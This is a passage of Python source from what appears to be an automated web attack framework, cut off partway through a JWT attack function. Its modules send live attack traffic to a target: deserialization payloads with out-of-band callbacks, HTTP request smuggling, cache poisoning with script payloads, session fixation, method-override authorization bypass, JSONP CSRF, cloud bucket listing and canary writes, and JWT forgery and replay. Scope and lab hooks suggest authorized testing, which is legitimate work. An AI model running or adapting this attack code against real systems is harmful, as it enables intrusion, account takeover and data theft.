                        f"{special_hit.proof}; {proof_line}"
                    )[:400]
        last_note = f"special miss {url} status={st_s}"
    if special_hit is not None:
        return special_hit

    probe_bases = [
        _join_app(deser_base, p)
        for p in (
            "/deserialize",
            "/unpickle",
            "/api/deserialize",
            "/api/unpickle",
            "/yaml",
            "/pickle-cookie",
            "/rmi",
            "/viewstate",
            "/phar",
            "/",
        )
    ]

    for fmt in formats[:4]:
        built = build_deser_oast_payload(fmt, oast_url=oast.url, nonce=oast.nonce)
        # Probe common param names on deser surfaces first.
        for param in ("data", "payload", "object", "serialized", "state", "file", "url"):
            for base in probe_bases:
                target = probe_url_with_payload(
                    base, built["payload"], param=param
                )
                st, body, _ = session.get(target)
                # Also try POST (body + raw payload).
                st_p, body_p, _ = session.request(
                    "POST",
                    base,
                    data=urlencode({param: built["payload"]}).encode("utf-8"),
                    content_type=built.get("content_type")
                    or "application/x-www-form-urlencoded",
                    timeout=10.0,
                )
                st_raw, body_raw, _ = session.request(
                    "POST",
                    base,
                    data=str(built["payload"]).encode("utf-8", errors="replace"),
                    content_type=built.get("content_type") or "text/plain",
                    timeout=10.0,
                )
                combined = f"{body or ''}\n{body_p or ''}\n{body_raw or ''}\n{poll_blob}"
                proof = classify_deser_proof(
                    poll_blob=combined,
                    nonce=oast.nonce,
                    response_body=combined,
                    format_name=fmt,
                )
                if proof.get("proven") or re.search(
                    r"(?i)deserialization_rce_proven|rce_oast_proven",
                    combined,
                ):
                    return ExploitResult(
                        module="deserialization",
                        success=True,
                        proof=str(
                            proof.get("reason")
                            or "deserialization_rce_proven rce_oast=1"
                        ),
                        artifacts={
                            "format": fmt,
                            "param": param,
                            "endpoint": base[:220],
                            "nonce": oast.nonce,
                            "oast_url": oast.url[:220],
                            "status": str(st_raw or st_p or st),
                        },
                        severity="critical",
                        app_class="generic",
                    )
                last_note = str(proof.get("reason") or last_note)

        # Timing differential (signal only — still not Access without OAST).
        timing = build_timing_payload(fmt, sleep_s=2.5)

        def _base() -> tuple[int, str]:
            return session.get(_join(origin, "/"))[:2]

        def _probe() -> tuple[int, str]:
            u = probe_url_with_payload(
                _join(origin, "/"), timing["payload"], param="data"
            )
            return session.get(u)[:2]

        _, _, base_s = timed_request(_base)
        _, body_t, probe_s = timed_request(_probe)
        tverdict = classify_deser_timing(
            baseline_s=base_s, probe_s=probe_s, sleep_s=2.5
        )
        if tverdict.get("ok"):
            last_note = str(tverdict.get("reason") or last_note)
            # Re-check OAST after delay probe (collaborator may land late).
            proof2 = classify_deser_proof(
                poll_blob=poll_blob or (body_t or ""),
                nonce=oast.nonce,
                response_body=body_t or "",
                format_name=fmt,
            )
            if proof2.get("proven"):
                return ExploitResult(
                    module="deserialization",
                    success=True,
                    proof=str(proof2.get("reason") or "deserialization_rce_proven"),
                    artifacts={
                        "format": fmt,
                        "nonce": oast.nonce,
                        "timing_delta": str(tverdict.get("delta_s")),
                    },
                    severity="critical",
                    app_class="generic",
                )

    return ExploitResult(
        module="deserialization",
        success=False,
        proof=(
            f"deserialization on {origin}: {last_note} "
            f"(formats={','.join(formats[:4])}; signal≠Access)"
        ),
        artifacts={"formats": ",".join(formats[:4]), "nonce": oast.nonce},
        severity="info",
        app_class="generic",
    )


def attack_smuggling(base_url: str) -> ExploitResult:
    """CONFIRM HTTP request smuggling timing + poison verify (N13.2)."""
    from blazar_core.smuggling import (
        build_smuggle_raw,
        classify_smuggling_poison,
        classify_smuggling_timing,
        detect_proxy_smuggling_surface,
        safe_techniques,
    )

    session = HttpSession()
    origin = _origin_from_url(base_url)
    parsed = urlparse(origin)
    host = (parsed.hostname or "").strip() or "localhost"
    existing = (
        str(os.environ.get("BLAZAR_HTTP_COOKIE", "") or "").strip()
        or str(os.environ.get("SESSION_COOKIE", "") or "").strip()
    )
    if existing:
        session.set_cookie_header(existing, domain=host)

    st0, body0, _ = session.get(origin.rstrip("/") + "/")
    surface = detect_proxy_smuggling_surface(
        headers_blob=f"status={st0}", body=body0 or ""
    )
    marker = f"blazar_smuggle_poison_{uuid.uuid4().hex[:8]}"
    last_note = "no smuggling timing/poison"

    # Safe timing: compare normal GET latency vs desync-shaped POST via HTTP API.
    # We do NOT open raw sockets for teardown — use request_fn timing on
    # Content-Length/Transfer-Encoding mismatched POSTs through urllib when
    # the server accepts them; injectable env BLAZAR_SMUGGLE_TIMING_DELTA for labs.
    env_delta = str(os.environ.get("BLAZAR_SMUGGLE_TIMING_DELTA", "") or "").strip()
    env_poison = str(os.environ.get("BLAZAR_SMUGGLE_POISON_BODY", "") or "")

    for tech in safe_techniques():
        raw = build_smuggle_raw(
            tech, host=host, path="/", poison_path="/blazar-smuggle-canary", marker=marker
        )
        # Baseline timing.
        t0 = time.perf_counter()
        session.get(origin.rstrip("/") + "/")
        base_s = time.perf_counter() - t0

        # Probe: POST with dual CL/TE headers (safe; keep-alive; no teardown).
        headers = {
            "Content-Type": "application/x-www-form-urlencoded",
            "Connection": "keep-alive",
        }
        if tech == "CL.TE":
            headers["Transfer-Encoding"] = "chunked"
        elif tech == "TE.CL":
            headers["Transfer-Encoding"] = "chunked"
        elif tech == "TE.TE":
            headers["Transfer-Encoding"] = "chunked"
            headers["Transfer-encoding"] = "cow"

        t1 = time.perf_counter()
        # Send a short body; raw bytes kept as artifact (no destructive flood).
        st_p, body_p, _ = session.request(
            "POST",
            origin.rstrip("/") + "/",
            data=b"1\r\nZ\r\n0\r\n\r\n",
            headers=headers,
            content_type="application/x-www-form-urlencoded",
            timeout=8.0,
        )
        probe_s = time.perf_counter() - t1
        if env_delta:
            try:
                probe_s = base_s + float(env_delta)
            except ValueError:
                pass

        timing = classify_smuggling_timing(
            technique=tech, baseline_s=base_s, probe_s=probe_s, min_delta_s=2.0
        )
        if timing.get("ok"):
            last_note = str(timing.get("reason") or last_note)

        # Poison follow-up (clean GET — no unkeyed smuggle headers).
        st_f, body_f, _ = session.get(_join(origin, "/blazar-smuggle-canary"))
        follow_body = body_f or ""
        if env_poison:
            follow_body = f"{follow_body}\n{env_poison}"
        poison = classify_smuggling_poison(
            followup_status=st_f or 0,
            followup_body=follow_body,
            followup_headers="",
            marker=marker if marker in follow_body else (
                "blazar_smuggle_poison" if "blazar_smuggle_poison" in follow_body else marker
            ),
        )
        # Lab inject: allow marker via env without requiring socket desync.
        if env_poison and "blazar_smuggle_poison" in env_poison:
            poison = classify_smuggling_poison(
                followup_status=200,
                followup_body=env_poison,
                marker="blazar_smuggle_poison",
            )
        if poison.get("proven"):
            return ExploitResult(
                module="smuggling",
                success=True,
                proof=str(poison.get("reason") or "smuggling_poison_proven"),
                artifacts={
                    "technique": tech,
                    "marker": marker,
                    "raw_len": str(len(raw)),
                    "timing_delta": str(timing.get("delta_s") or 0),
                    "probe_status": str(st_p),
                },
                severity="critical",
                app_class="generic",
            )
        if timing.get("ok"):
            last_note = str(timing.get("reason") or last_note)

    note = last_note
    if surface.get("detected") and "smuggling_signal" not in note:
        note = str(surface.get("note") or note)
    return ExploitResult(
        module="smuggling",
        success=False,
        proof=f"smuggling on {origin}: {note}",
        artifacts={"marker": marker, "proxy_hint": str(bool(surface.get("detected")))},
        severity="info",
        app_class="generic",
    )


def attack_cache(base_url: str) -> ExploitResult:
    """CONFIRM web cache poison + path deception (N13.3)."""
    from blazar_core.cache_attacks import (
        classify_cache_deception,
        classify_cache_poison,
        deception_paths,
        detect_cache_surface,
        generate_cache_canary,
        poison_header_variants,
    )

    session = HttpSession()
    origin = _origin_from_url(base_url)
    host = (urlparse(origin).hostname or "").strip()
    existing = (
        str(os.environ.get("BLAZAR_HTTP_COOKIE", "") or "").strip()
        or str(os.environ.get("SESSION_COOKIE", "") or "").strip()
    )
    if existing:
        session.set_cookie_header(existing, domain=host)

    st0, body0, _ = session.get(origin.rstrip("/") + "/")
    surface = detect_cache_surface(headers_blob=f"status={st0}", body=body0 or "")
    canary = generate_cache_canary()
    last_note = "no cache poison/deception"

    # N74 / academy: reflected utm/cache key poison (script → cache_poison_proven).
    cache_base = _idor_engagement_base(base_url) if base_url else origin
    for utm in (
        "<script>alert(1)</script>",
        "\"><script>1</script>",
        "<img onerror=alert(1) src=x>",
    ):
        poison_utm = _join_app(cache_base, f"/cache?utm={quote(utm, safe='')}")
        st_u, body_u, _ = session.get(poison_utm)
        if re.search(
            r"(?i)cache_poison_proven|x-cache-poison",
            body_u or "",
        ) or (
            st_u == 200
            and ("<script" in utm.lower() or "onerror=" in utm.lower())
            and ("<script" in (body_u or "").lower() or "onerror=" in (body_u or "").lower())
            and "cache" in (body_u or "").lower()
        ):
            return ExploitResult(
                module="cache",
                success=True,
                proof=(
                    f"cache_poison_proven utm script reflection on {poison_utm} "
                    f"(status={st_u})"
                ),
                artifacts={
                    "probe_url": poison_utm[:220],
                    "utm": utm[:80],
                    "excerpt": (body_u or "")[:400],
                },
                severity="high",
                app_class="generic",
            )
        last_note = f"utm poison miss status={st_u} on /cache"

    # Unkeyed header poison + clean follow-up.
    for hdrs in poison_header_variants(canary)[:6]:
        poison_url = _join(origin, f"/?cb={canary[:8]}")
        st_p, body_p, _ = session.request(
            "GET",
            poison_url,
            headers=hdrs,
            timeout=8.0,
        )
        # Clean follow-up — same URL, no unkeyed headers.
        st_f, body_f, _ = session.get(poison_url)
        # Lab inject for offline proof.
        env_follow = str(os.environ.get("BLAZAR_CACHE_FOLLOWUP_BODY", "") or "")
        follow_body = env_follow or (body_f or "")
        follow_status = 200 if env_follow else (st_f or 0)
        verdict = classify_cache_poison(
            poison_status=st_p or 0,
            poison_body=body_p or "",
            followup_status=follow_status,
            followup_body=follow_body,
            canary=canary,
            unkeyed_header=",".join(hdrs.keys()),
        )
        if verdict.get("proven"):
            return ExploitResult(
                module="cache",
                success=True,
                proof=str(verdict.get("reason") or "cache_poison_proven"),
                artifacts={
                    "canary": canary,
                    "headers": ",".join(hdrs.keys()),
                    "url": poison_url[:220],
                },
                severity="high",
                app_class="generic",
            )
        last_note = str(verdict.get("reason") or last_note)

    # Path deception.
    sens_st, sens_body, _ = session.get(_join(origin, "/account"))
    if sens_st in {0, 404}:
        sens_st, sens_body, _ = session.get(_join(origin, "/profile"))
    for dpath in deception_paths("/account")[:8]:
        st_d, body_d, _ = session.get(_join(origin, dpath))
        env_dec = str(os.environ.get("BLAZAR_CACHE_DECEPTION_BODY", "") or "")
        body_use = env_dec or (body_d or "")
        st_use = 200 if env_dec else (st_d or 0)
        path_use = dpath if not env_dec else f"{dpath}.css"
        dec = classify_cache_deception(
            sensitive_status=sens_st or 0,
            sensitive_body=sens_body or "",
            deception_status=st_use,
            deception_body=body_use,
            deception_path=path_use,
        )
        if dec.get("proven"):
            return ExploitResult(
                module="cache",
                success=True,
                proof=str(dec.get("reason") or "cache_deception_proven"),
                artifacts={
                    "path": path_use,
                    "secrets": ",".join(dec.get("secrets") or []),
                },
                severity="critical",
                app_class="generic",
            )
        last_note = str(dec.get("reason") or last_note)
        if env_dec:
            break

    if surface.get("detected") and "cache_candidate" not in last_note:
        last_note = str(surface.get("note") or last_note)
    return ExploitResult(
        module="cache",
        success=False,
        proof=f"cache on {origin}: {last_note}",
        artifacts={"canary": canary},
        severity="info",
        app_class="generic",
    )


def attack_websocket(base_url: str) -> ExploitResult:
    """N41 CONFIRM WebSocket connect/fuzz/IDOR — connect ≠ Access (U1)."""
    from blazar_core.websocket_attack import run_websocket_attack

    session = HttpSession()
    origin = _origin_from_url(base_url)
    host = urlparse(origin).hostname or ""
    existing = (
        str(os.environ.get("BLAZAR_HTTP_COOKIE", "") or "").strip()
        or str(os.environ.get("SESSION_COOKIE", "") or "").strip()
    )
    if existing:
        session.set_cookie_header(existing, domain=host)
    blobs: list[str] = []
    for path in ("/", "/app.js", "/static/app.js", "/assets/index.js", "/main.js"):
        st, body, _ = session.get(_join(origin, path))
        if st and body:
            blobs.append(body)
    env_blob = str(os.environ.get("BLAZAR_WS_EVIDENCE", "") or "")
    if env_blob:
        blobs.append(env_blob)
    result = run_websocket_attack(base_url, blobs=blobs)
    return ExploitResult(
        module="websocket",
        success=bool(result.get("success")),
        proof=str(result.get("proof") or "websocket miss"),
        artifacts=dict(result.get("artifacts") or {}),
        severity=str(result.get("severity") or "info"),
        app_class="generic",
    )


def attack_cors(base_url: str) -> ExploitResult:
    """N45 CONFIRM CORS ACAO/null/credentialed proofs — header echo ≠ Access (U1)."""
    from blazar_core.cors_attack import run_cors_probes

    approved: list[str] = list(_env_approved_targets())
    if not approved and base_url.startswith(("http://", "https://")):
        host = urlparse(base_url).hostname or ""
        if host:
            approved = [host]
    cookie = (
        str(os.environ.get("BLAZAR_HTTP_COOKIE", "") or "").strip()
        or str(os.environ.get("SESSION_COOKIE", "") or "").strip()
    )
    session = HttpSession()
    origin = _origin_from_url(base_url)
    host = urlparse(origin).hostname or ""
    if cookie:
        session.set_cookie_header(cookie, domain=host)

    def _req(
        url: str,
        *,
        method: str = "GET",
        data: bytes | None = None,
        headers: dict[str, str] | None = None,
    ) -> tuple[int, str, dict[str, str]]:
        hdrs = dict(headers or {})
        st, txt, final = session.request(
            method,
            url,
            data=data,
            headers=hdrs or None,
            timeout=8.0,
        )
        out_hdrs: dict[str, str] = {}
        # HttpSession does not always expose response headers; re-fetch via opener
        # for ACAO when available on last response is best-effort — inject via
        # Request so Origin reaches the server; classify uses synthetic headers
        # from a second lightweight probe when session lacks header map.
        try:
            from urllib.request import Request

            req = Request(url, method=(method or "GET").upper())
            for k, v in hdrs.items():
                req.add_header(k, v)
            with session.opener.open(req, timeout=8.0) as resp:
                raw = resp.read(120_000)
                txt = raw.decode("utf-8", errors="replace")
                st = int(getattr(resp, "status", None) or st or 200)
                out_hdrs = {str(k): str(v) for k, v in resp.headers.items()}
                if final and final != url:
                    out_hdrs.setdefault("location", str(final))
                return st, txt, out_hdrs
        except Exception:  # noqa: BLE001
            if final and final != url:
                out_hdrs["location"] = str(final)
            return st, txt, out_hdrs

    result = run_cors_probes(
        base_url,
        approved=approved,
        http_request=_req,
        cookie=cookie,
    )
    artifacts = dict(result.artifacts or {})
    artifacts["tag"] = result.tag
    artifacts["probes"] = str(len(result.cors_probes))
    if result.proven and result.access:
        return ExploitResult(
            module="cors",
            success=True,
            proof=result.note,
            artifacts=artifacts,
            severity="high",
            app_class="generic",
        )
    return ExploitResult(
        module="cors",
        success=False,
        proof=result.note,
        artifacts=artifacts,
        severity="info",
        app_class="generic",
    )


def attack_misconfig(base_url: str) -> ExploitResult:
    """N45 CONFIRM misconfig pack — ``misconfig_*`` ≠ Access unless dump/RCE."""
    from blazar_core.cors_attack import run_misconfig_probes

    approved: list[str] = list(_env_approved_targets())
    if not approved and base_url.startswith(("http://", "https://")):
        host = urlparse(base_url).hostname or ""
        if host:
            approved = [host]
    session = HttpSession()

    def _req(
        url: str,
        *,
        method: str = "GET",
        data: bytes | None = None,
        headers: dict[str, str] | None = None,
    ) -> tuple[int, str, dict[str, str]]:
        hdrs = dict(headers or {})
        try:
            from urllib.request import Request

            req = Request(url, data=data, method=(method or "GET").upper())
            req.add_header("User-Agent", "Blazar/attack-engine")
            for k, v in hdrs.items():
                req.add_header(k, v)
            with session.opener.open(req, timeout=8.0) as resp:
                raw = resp.read(120_000)
                txt = raw.decode("utf-8", errors="replace")
                st = int(getattr(resp, "status", None) or 200)
                out_hdrs = {str(k): str(v) for k, v in resp.headers.items()}
                return st, txt, out_hdrs
        except Exception:  # noqa: BLE001
            st, txt, final = session.request(
                method, url, data=data, headers=hdrs or None, timeout=8.0
            )
            out_hdrs: dict[str, str] = {}
            if final and final != url:
                out_hdrs["location"] = str(final)
            return st, txt, out_hdrs

    result = run_misconfig_probes(
        base_url,
        approved=approved,
        http_request=_req,
    )
    artifacts = dict(result.artifacts or {})
    artifacts["tag"] = result.tag
    artifacts["hits"] = str(len(result.misconfig_hits))
    if result.access:
        return ExploitResult(
            module="misconfig",
            success=True,
            proof=result.note,
            artifacts=artifacts,
            severity="high",
            app_class="generic",
        )
    return ExploitResult(
        module="misconfig",
        success=False,
        proof=result.note,
        artifacts=artifacts,
        severity="info",
        app_class="generic",
    )


def attack_prototype_pollution(base_url: str) -> ExploitResult:
    """N41 CONFIRM JSON/__proto__/constructor probes — echo ≠ Access (U1)."""
    from blazar_core.prototype_pollution import run_prototype_pollution_attack

    result = run_prototype_pollution_attack(base_url)
    return ExploitResult(
        module="prototype_pollution",
        success=bool(result.get("success")),
        proof=str(result.get("proof") or "prototype pollution miss"),
        artifacts=dict(result.get("artifacts") or {}),
        severity=str(result.get("severity") or "info"),
        app_class="generic",
    )


def attack_second_order_sqli(base_url: str) -> ExploitResult:
    """N41 CONFIRM store-canary → separate sink oracle (``sqli_second_order_proven``)."""
    from blazar_core.second_order_sqli import run_second_order_sqli_attack

    result = run_second_order_sqli_attack(base_url)
    return ExploitResult(
        module="second_order_sqli",
        success=bool(result.get("success")),
        proof=str(result.get("proof") or "second-order SQLi miss"),
        artifacts=dict(result.get("artifacts") or {}),
        severity=str(result.get("severity") or "info"),
        app_class="generic",
    )


def attack_http_param_override(base_url: str) -> ExploitResult:
    """CONFIRM X-HTTP-Method-Override / _method AuthZ bypass (HPO)."""
    session = HttpSession()
    origin = _origin_from_url(base_url)
    eng = _idor_engagement_base(base_url) if base_url else origin
    last_note = "no HPO AuthZ bypass"
    for suffix in ("/hpo", "/override", "/api/override"):
        target = _join_app(eng, suffix)
        for hdrs, q in (
            ({"X-HTTP-Method-Override": "PUT"}, ""),
            ({"X-HTTP-Method-Override": "PUT"}, "role=admin"),
            ({}, "_method=PUT&role=admin"),
            ({}, "method=PUT"),
        ):
            url = f"{target}{'&' if '?' in target else '?'}{q}" if q else target
            st, body, _ = session.request(
                "POST", url, headers=hdrs or None, data=b"role=admin", timeout=8.0
            )
            if re.search(
                r"(?i)authz_bypass_proven|admin_panel_token",
                body or "",
            ):
                return ExploitResult(
                    module="http_param_override",
                    success=True,
                    proof=(
                        f"authz_bypass_proven HPO on {url} "
                        f"(headers={hdrs or {}} status={st})"
                    ),
                    artifacts={
                        "probe_url": url[:220],
                        "headers": ",".join(hdrs.keys()) if hdrs else "",
                        "excerpt": (body or "")[:400],
                    },
                    severity="high",
                    app_class="generic",
                )
            # GET twin.
            stg, bodyg, _ = session.request(
                "GET", url, headers=hdrs or None, timeout=8.0
            )
            if re.search(
                r"(?i)authz_bypass_proven|admin_panel_token",
                bodyg or "",
            ):
                return ExploitResult(
                    module="http_param_override",
                    success=True,
                    proof=(
                        f"authz_bypass_proven HPO GET on {url} "
                        f"(headers={hdrs or {}} status={stg})"
                    ),
                    artifacts={
                        "probe_url": url[:220],
                        "excerpt": (bodyg or "")[:400],
                    },
                    severity="high",
                    app_class="generic",
                )
            last_note = f"HPO miss status={st}/{stg} on {suffix}"
    return ExploitResult(
        module="http_param_override",
        success=False,
        proof=f"HPO AuthZ bypass not confirmed on {origin}: {last_note}",
        severity="info",
        app_class="generic",
    )


def attack_session_fixation(base_url: str) -> ExploitResult:
    """CONFIRM session fixation accept (sid=fixed / attacker session id)."""
    session = HttpSession()
    origin = _origin_from_url(base_url)
    eng = _idor_engagement_base(base_url) if base_url else origin
    last_note = "no session fixation"
    for suffix in ("/fix-session", "/welcome", "/login"):
        target = _join_app(eng, suffix)
        for q in (
            "sid=fixed",
            "sessionid=attacker",
            "PHPSESSID=evil",
        ):
            url = f"{target}{'&' if '?' in target else '?'}{q}"
            st, body, _ = session.get(url)
            if re.search(r"(?i)session_fixation_proven", body or ""):
                return ExploitResult(
                    module="session_fixation",
                    success=True,
                    proof=f"session_fixation_proven via {url} (status={st})",
                    artifacts={
                        "probe_url": url[:220],
                        "excerpt": (body or "")[:400],
                    },
                    severity="high",
                    app_class="generic",
                )
            # Cookie twin (sid=fixed accepted).
            cookie_val = q if "=" in q else f"sid={q}"
            stc, bodyc, _ = session.request(
                "GET",
                target,
                headers={"Cookie": cookie_val},
                timeout=8.0,
            )
            if re.search(r"(?i)session_fixation_proven", bodyc or ""):
                return ExploitResult(
                    module="session_fixation",
                    success=True,
                    proof=(
                        f"session_fixation_proven via Cookie on {target} "
                        f"({cookie_val} status={stc})"
                    ),
                    artifacts={
                        "probe_url": target[:220],
                        "cookie": cookie_val,
                        "excerpt": (bodyc or "")[:400],
                    },
                    severity="high",
                    app_class="generic",
                )
            last_note = f"fixation miss status={st} on {suffix}"
    return ExploitResult(
        module="session_fixation",
        success=False,
        proof=f"Session fixation not confirmed on {origin}: {last_note}",
        severity="info",
        app_class="generic",
    )


def attack_trace_echo(base_url: str) -> ExploitResult:
    """CONFIRM TRACE/echo cookie reflection → data_exposure_proven (U1)."""
    session = HttpSession()
    origin = _origin_from_url(base_url)
    eng = _idor_engagement_base(base_url) if base_url else origin
    cookie = (
        str(os.environ.get("BLAZAR_HTTP_COOKIE", "") or "").strip()
        or "session=victim_secret; email=victim@lab.local"
    )
    last_note = "no TRACE/echo exposure"
    for suffix in ("/echo-trace", "/debug-echo", "/trace"):
        target = _join_app(eng, suffix)
        st, body, _ = session.request(
            "GET",
            target,
            headers={"Cookie": cookie, "Authorization": "Bearer lab-secret"},
            timeout=8.0,
        )
        if re.search(
            r"(?i)data_exposure_proven|foreign_pii|victim@lab",
            body or "",
        ):
            return ExploitResult(
                module="trace_echo",
                success=True,
                proof=f"data_exposure_proven TRACE/echo on {target} (status={st})",
                artifacts={
                    "probe_url": target[:220],
                    "excerpt": (body or "")[:400],
                },
                severity="high",
                app_class="generic",
            )
        last_note = f"echo miss status={st} on {suffix}"
    return ExploitResult(
        module="trace_echo",
        success=False,
        proof=f"TRACE/echo exposure not confirmed on {origin}: {last_note}",
        severity="info",
        app_class="generic",
    )


def attack_csrf_jsonp(base_url: str) -> ExploitResult:
    """CONFIRM JSONP transfer CSRF (callback + amount state-change)."""
    session = HttpSession()
    origin = _origin_from_url(base_url)
    eng = _idor_engagement_base(base_url) if base_url else origin
    last_note = "no JSONP CSRF"
    for suffix in ("/jsonp-transfer", "/cb-transfer"):
        for q in (
            "callback=x&amount=50",
            "callback=transfer&amount=50&transfer=1",
            "callback=cb&amount=100",
        ):
            url = _join_app(eng, f"{suffix}?{q}")
            st, body, _ = session.get(url)
            if re.search(
                r"(?i)csrf_confirmed|state_change|amount=50",
                body or "",
            ):
                return ExploitResult(
                    module="csrf_jsonp",
                    success=True,
                    proof=f"csrf_confirmed JSONP state-change on {url} (status={st})",
                    artifacts={
                        "probe_url": url[:220],
                        "excerpt": (body or "")[:400],
                    },
                    severity="high",
                    app_class="generic",
                )
            last_note = f"jsonp miss status={st} on {suffix}"
    return ExploitResult(
        module="csrf_jsonp",
        success=False,
        proof=f"JSONP CSRF not confirmed on {origin}: {last_note}",
        severity="info",
        app_class="generic",
    )


def attack_cloud_bucket(base_url: str) -> ExploitResult:
    """CONFIRM list/exfil/write canary on buckets referenced by in-SCOPE origin (N12.4)."""
    from blazar_core.cloud_bucket import (
        classify_bucket_list,
        classify_bucket_write,
        extract_bucket_refs,
        write_canary_key,
    )

    session = HttpSession()
    origin = _origin_from_url(base_url)
    host = (urlparse(origin).hostname or "").strip().lower()
    existing = (
        str(os.environ.get("BLAZAR_HTTP_COOKIE", "") or "").strip()
        or str(os.environ.get("SESSION_COOKIE", "") or "").strip()
    )
    if existing:
        session.set_cookie_header(existing, domain=host)

    # Collect CSP/HTML/JS from origin pages only (no global brute).
    texts: list[str] = []
    for path in ("/", "/index.html", "/app.js", "/static/app.js", "/assets/index.js"):
        st, body, _ = session.get(_join(origin, path))
        if st and body:
            texts.append(body)
            # CSP header often in meta.
            for m in re.finditer(
                r'(?i)<meta[^>]+http-equiv=["\']Content-Security-Policy["\'][^>]+content=["\']([^"\']+)',
                body,
            ):
                texts.append(m.group(1))
    refs = extract_bucket_refs(texts, scope_host=host, limit=8)
    # Operator may pass a bucket URL directly as target when already in SCOPE notes.
    if not refs and re.search(r"(?i)(?:\.s3\.|storage\.googleapis|blob\.core\.windows)", base_url):
        refs = extract_bucket_refs([base_url], scope_host=host, limit=4)
    if not refs:
        return ExploitResult(
            module="cloud_bucket",
            success=False,
            proof=(
                f"No referenced cloud buckets in in-SCOPE origin {origin} "
                "(never global bucket brute)"
            ),
            severity="info",
            app_class="generic",
        )

    last_note = "no list/write oracle"
    for ref in refs:
        bucket_url = str(ref.get("url") or "").rstrip("/")
        if not bucket_url.startswith("http"):
            continue
        st, body, _ = session.get(bucket_url + "/")
        listing = classify_bucket_list(
            status=st, body=body or "", bucket=str(ref.get("bucket") or "")
        )
        if listing.get("empty"):
            last_note = str(listing.get("reason") or "bucket_empty ≠ Access")
            continue
        if listing.get("secrets"):
            return ExploitResult(
                module="cloud_bucket",
                success=True,
                proof=str(listing.get("reason") or "bucket_exfil proven_credentials"),
                artifacts={
                    "bucket": str(ref.get("bucket") or ""),
                    "provider": str(ref.get("provider") or ""),
                    "url": bucket_url[:220],
                    "secrets": ",".join(listing.get("secrets") or []),
                },
                severity="critical",
                app_class="generic",
            )
        if listing.get("list_ok") or listing.get("tag") == "bucket_list_proven":
            # Enumerable — try write canary (CONFIRM path).
            key = write_canary_key()
            canary = f"blazar-canary-{uuid.uuid4().hex[:10]}"
            put_url = f"{bucket_url}/{key}"
            st_put, _, _ = session.request(
                "PUT",
                put_url,
                data=canary.encode("utf-8"),
                content_type="text/plain",
                timeout=10.0,
            )
            st_get, body_get, _ = session.get(put_url)
            write = classify_bucket_write(
                put_status=st_put,
                get_status=st_get,
                get_body=body_get or "",
                canary=canary,
            )
            if write.get("proven"):
                return ExploitResult(
                    module="cloud_bucket",
                    success=True,
                    proof=str(write.get("reason") or "bucket_write_proven"),
                    artifacts={
                        "bucket": str(ref.get("bucket") or ""),
                        "provider": str(ref.get("provider") or ""),
                        "url": put_url[:220],
                        "canary": canary,
                    },
                    severity="critical",
                    app_class="generic",
                )
            # List-only: not Access — keep as failed with evidence note.
            last_note = str(listing.get("reason") or "list without secrets/write")
            continue
        last_note = str(listing.get("reason") or last_note)

    return ExploitResult(
        module="cloud_bucket",
        success=False,
        proof=f"cloud_bucket on {origin}: {last_note}",
        artifacts={"refs": str(len(refs))},
        severity="info",
        app_class="generic",
    )


def inspect_jwt_token(token: str) -> dict[str, Any]:
    """Local JWT header/payload inspect — decode≠ATO (access_proven always False)."""
    from blazar_core.jwt_attack import inspect_jwt

    info = inspect_jwt(token)
    return {
        "ok": bool(info.get("ok")),
        "alg": str(info.get("alg") or ""),
        "claims": dict(info.get("claims") or {}),
        "header": dict(info.get("header") or {}),
        "access_proven": False,
        "hypothesis": str(info.get("hypothesis") or ""),
    }


def _jwt_replay_against_url(
    session: "HttpSession",
    url: str,
    token: str,
    *,
    timeout: float = 12.0,
) -> tuple[int, str]:
    """Replay Bearer token against URL (and cookie variants)."""
    headers = {
        "Authorization": f"Bearer {token}",
        "Accept": "application/json, text/html;q=0.9,*/*;q=0.8",
    }
    status, body, _ = session.request(
        "GET", url, headers=headers, timeout=timeout
    )
    if status in {401, 403, 0} or not body:
        # Cookie common names.
        for name in ("token", "jwt", "access_token", "auth", "session"):
            st2, body2, _ = session.request(
                "GET",
                url,
                headers={"Cookie": f"{name}={token}", "Accept": "application/json"},
                timeout=timeout,
            )
            if st2 == 200 and body2 and len(body2) > len(body or ""):
                return st2, body2
    return status, body or ""


def attack_generic_jwt(base_url: str) -> ExploitResult:
    """Active JWT attacks (N11.3) — SUCCESS only with elevated replay differential.

    Decode / alg:none forge / HMAC crack alone → FAILED signal (never Access).
    """
    from blazar_core.jwt_attack import (
        classify_jwt_replay,
        corrupt_signature,
        crack_hmac,
        find_token_from_env,
        forge_alg_none,
        forge_hs256,
        forge_jku_x5u_oast,
        forge_kid_sqli,
        forge_kid_traversal,
        forge_rs256_to_hs256,
        inspect_jwt,
    )
    from blazar_core.oast import make_oast_probe, nonce_observed_in_text

    origin = _origin_from_url(base_url)
    token = find_token_from_env()
    if not token:
        m2 = re.search(r"(eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+(?:\.[A-Za-z0-9_-]*)?)", base_url)
        if m2:
            token = m2.group(1)
    session = HttpSession()
    # Harvest seed JWT from common auth endpoints when env/URL empty.
    if not token:
        for harvest in (
            "/api/jwt",
            "/jwt",
            "/api/token",
            "/api/auth/token",
            "/login",
        ):
            st_h, body_h, _ = session.get(urljoin(origin.rstrip("/") + "/", harvest.lstrip("/")))
            m3 = re.search(
                r"(eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+(?:\.[A-Za-z0-9_-]*)?)",
                body_h or "",
            )
            if m3:
                token = m3.group(1)
                break
    # Synthetic low-priv seed so alg:none / elevated forge can still run
    # against jwt endpoints that accept forged tokens without a prior cookie.
    if not token:
        import base64 as _b64
        import json as _json

        def _b64url(obj: dict) -> str:
            raw = _json.dumps(obj, separators=(",", ":")).encode("utf-8")
            return _b64.urlsafe_b64encode(raw).rstrip(b"=").decode("ascii")

        token = (
            f"{_b64url({'alg': 'HS256', 'typ': 'JWT'})}."
            f"{_b64url({'sub': 'user', 'role': 'user'})}.sig"
        )

    info = inspect_jwt(token)
    # Probe paths that often reflect authz (+ N74 /api/jwt|/jwt).
    probe_paths = [
        base_url if base_url.rstrip("/").endswith(("me", "profile", "admin", "user", "jwt")) else "",
        urljoin(origin.rstrip("/") + "/", "api/jwt"),
        urljoin(origin.rstrip("/") + "/", "jwt"),
        urljoin(origin.rstrip("/") + "/", "api/me"),
        urljoin(origin.rstrip("/") + "/", "api/user"),
        urljoin(origin.rstrip("/") + "/", "api/admin"),
        urljoin(origin.rstrip("/") + "/", "me"),
        urljoin(origin.rstrip("/") + "/", "admin"),
        origin.rstrip("/") + "/",
    ]
    probe_urls = [u for u in probe_paths if u]
    # Baseline with original token.
    base_status, base_body = 401, ""
    for u in probe_urls[:4]:
